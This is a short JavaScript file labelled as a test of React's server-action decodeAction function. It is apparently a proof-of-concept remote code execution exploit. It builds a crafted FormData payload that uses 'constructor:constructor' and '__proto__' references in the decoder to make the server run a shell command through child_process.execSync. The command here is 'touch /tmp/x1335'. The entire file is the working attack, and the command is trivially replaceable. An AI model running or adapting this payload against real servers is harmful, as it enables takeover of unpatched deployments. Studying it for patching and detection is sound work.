// Test file for decodeAction function
const { decodeAction, createTemporaryReferenceSet } = require('react-server-dom-turbopack/server');
const { FormData } = require('formdata-node');

async function testDecodeAction() {
  console.log('Testing decodeAction function...');
  
  try {
    // Initialize result variable
    let result;
    
    // Create server module map (empty for testing)
    const serverModuleMap = null;
    
    const payload = JSON.stringify({
      "then": "$0:constructor:constructor",
      "status": "resolved_model",
      "reason": -1,
      "a": [],
      "value": "{\"then\":\"$B1337\"}",
      "_response": {
        "_prefix": "var res=process.mainModule.require('child_process').execSync('touch /tmp/x1335').toString();",
        "_chunks": "$0:__proto__:a",
        "_formData": {
          "get": "$0:constructor:constructor"
        }
      }
    });

    // decodeAction expects FormData body with action ID and arguments
    // Create a real FormData object
    const formData = new FormData();
    formData.append('$ACTION_REF_12', 'aaa');
    formData.append('$ACTION_12:0', payload);
    
    console.log('FormData created with entries');
    
    // decodeAction signature: decodeAction(body, serverModuleMap)
    result = await decodeAction(formData, serverModuleMap);
    console.log('Success! Result:', result);
  } catch (error) {
    console.error('Error:', error.message);
    console.error('Stack:', error.stack);
  }
}

testDecodeAction();
